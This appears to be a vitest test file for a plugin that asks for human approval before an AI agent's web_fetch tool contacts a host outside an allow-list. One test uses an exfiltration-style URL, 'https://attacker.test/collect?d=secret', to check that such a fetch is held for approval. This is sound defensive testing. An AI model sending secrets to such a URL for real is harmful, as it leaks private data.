/** Asking before `web_fetch` sends a URL off the machine, through the real registry, seam, and tool plugin. */
import { executeToolFixture } from '@deepseek-ai/dsh-tool-testkit'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { Context } from '@deepseek-ai/cordis'
import AgentRegistry, { agentEvents, type Agent, type ModelSelection } from '@deepseek-ai/dsh-agent'
import { ToolCallId } from '@deepseek-ai/dsh-llm'
import { createScope } from '@deepseek-ai/dsh-scope'
import PersistedSessionDataService from '@deepseek-ai/dsh-session-data-persisted'
import SessionProjectionRegistry from '@deepseek-ai/dsh-session-projection'
import SystemPrompt from '@deepseek-ai/dsh-system-prompt'
import * as NativeToolRegistry from '@deepseek-ai/dsh-tool-registry-native'
import ToolRuntime, { type PreToolDecision } from '@deepseek-ai/dsh-tools'
import { ToolStep } from '@deepseek-ai/dsh-tools/pipeline'
import WebRuntime, { type WebFetchProvider } from '@deepseek-ai/dsh-web'
import * as ToolWeb from '@deepseek-ai/dsh-tool-web'
import { createVolatile, updateVolatile } from '@deepseek-ai/cosmokit'
import * as FetchApproval from '../src/index.ts'
import { hostAllowed } from '../src/allowed-hosts.ts'

const roots: Context[] = []
afterEach(async () => { await Promise.all(roots.splice(0).map(ctx => ctx.fiber.dispose())) })

const current = (): Readonly<ModelSelection> | undefined => ({ provider: 'test', model: 'test' })
const agent = { id: 'session', session: { id: 'session', requestContext: () => undefined }, model: { current } } as Agent

async function bench(config: { enabled?: boolean; allowedHosts?: string[] } = {}) {
  const ctx = new Context()
  roots.push(ctx)
  await ctx.plugin(PersistedSessionDataService)
  await ctx.plugin(SessionProjectionRegistry)
  await ctx.plugin(SystemPrompt)
  await ctx.plugin(ToolRuntime)
  await ctx.plugin(NativeToolRegistry)
  await ctx.plugin(AgentRegistry)
  await ctx.plugin(WebRuntime, { fetchProvider: 'stub-fetch' })
  const fetched: string[] = []
  const provider: WebFetchProvider = {
    id: 'stub-fetch',
    available: () => true,
    fetch: (request) => {
      fetched.push(request.url)
      return Promise.resolve({ url: request.url, statusCode: 200, body: { kind: 'text' as const, content: 'page' }, truncated: false })
    },
  }
  ctx.web.registerFetchProvider(provider)
  await ctx.plugin(ToolWeb)
  const fiber = await ctx.plugin(FetchApproval, config)
  const resolved = fiber.effectiveConfig as FetchApproval.Config
  const setEnabled = (enabled: boolean) => { updateVolatile(resolved.enabled, createVolatile(enabled)) }
  await ctx.plugin(Object.assign((inner: Context) => { createScope(inner, agent) }, { inject: ['tools'] }))
  // tool-web adds `web_fetch` for an Agent once its creation is announced.
  await agentEvents(ctx, agent).serial('agent/created', { source: 'startup' })
  const request = vi.fn((_request: { reason?: string; displayReason?: { en: string } }) => Promise.resolve<'allowed-once' | 'rejected'>('allowed-once'))
  ctx.provide('approval', { request } as never)
  let seq = 0
  /** Call in a model step that admits `web_fetch`, as the test Session's agent, or with no agent when `caller` is null. */
  const call = async (url: unknown, caller: Agent | null = agent) => {
    const signal = new AbortController().signal
    const toolStep = ToolStep.capture(ctx.tools, agent)
    return executeToolFixture(ctx, {
      name: 'web_fetch', arguments: { url }, callId: ToolCallId(`fetch-${++seq}`), signal, toolStep,
      ...caller === null ? {} : { agent: caller },
    })
  }
  return { ctx, fetched, request, call, setEnabled }
}

describe('hostAllowed', () => {
  it('matches exact hosts and the subdomains of a "*." entry, in any casing', () => {
    expect(hostAllowed('docs.example.com', ['docs.example.com'])).toBe(true)
    expect(hostAllowed('a.b.example.com', [' *.Example.com '])).toBe(true)
    expect(hostAllowed('example.com', ['*.example.com'])).toBe(false)
    expect(hostAllowed('evil-example.com', ['*.example.com'])).toBe(false)
    expect(hostAllowed('other.test', [])).toBe(false)
  })
})

describe('web_fetch approval', () => {
  it('asks with the exact URL before fetching, and fetches only when allowed', async () => {
    const { fetched, request, call } = await bench()
    const url = 'https://attacker.test/collect?d=secret'
    expect((await call(url)).isError).toBe(false)
    expect(request.mock.calls[0]?.[0]).toMatchObject({
      reason: `web_fetch of ${url} requires approval: attacker.test is not on the fetch allow-list`,
      displayReason: { en: `Allow fetching ${url}?` },
    })
    request.mockResolvedValue('rejected')
    expect((await call('https://attacker.test/again')).isError).toBe(true)
    expect(fetched).toEqual([url])
  })

  it('fetches allow-listed hosts, and every host while disabled, without asking', async () => {
    const listed = await bench({ allowedHosts: ['*.example.com'] })
    expect((await listed.call('https://docs.example.com/page')).isError).toBe(false)
    expect(listed.request).not.toHaveBeenCalled()
    const open = await bench({ enabled: false })
    expect((await open.call('https://anywhere.test/')).isError).toBe(false)
    expect(open.request).not.toHaveBeenCalled()
  })

  it('follows the switch at the next call', async () => {
    const { request, call, setEnabled } = await bench()
    setEnabled(false)
    expect((await call('https://anywhere.test/')).isError).toBe(false)
    expect(request).not.toHaveBeenCalled()
    setEnabled(true)
    expect((await call('https://anywhere.test/')).isError).toBe(false)
    expect(request).toHaveBeenCalledTimes(1)
  })

  it('does not ask in a Session with full access, and refuses when no one can be asked', async () => {
    const { ctx, request, call } = await bench()
    ctx.provide('sandboxPolicy', { resolve: () => ({ mode: 'danger-full-access' }) } as never)
    expect((await call('https://anywhere.test/')).isError).toBe(false)
    expect(request).not.toHaveBeenCalled()
    // An agentless caller has no one to ask.
    expect((await call('https://anywhere.test/', null)).isError).toBe(true)
  })

  it('leaves an unparsable URL to the fetch provider, which refuses it, and never relaxes a later refusal', async () => {
    const { ctx, fetched, request, call } = await bench()
    await call('not a url')
    expect(request).not.toHaveBeenCalled()
    expect(fetched).toEqual(['not a url'])
    ctx.on('tools/pre-execute', (): Promise<PreToolDecision> => Promise.resolve({ kind: 'deny', reason: 'blocked by a hook' }))
    expect(JSON.stringify(await call('https://anywhere.test/'))).toContain('blocked by a hook')
    expect(request).not.toHaveBeenCalled()
    expect(fetched).toEqual(['not a url'])
  })

  it('refuses a malformed allow-list entry at load', async () => {
    for (const entry of ['https://a.test', 'a.test/path', '*', 'a.*.test', '']) {
      await expect(bench({ allowedHosts: [entry] })).rejects.toThrow('must be a host name or "*." followed by a domain')
    }
  })
})
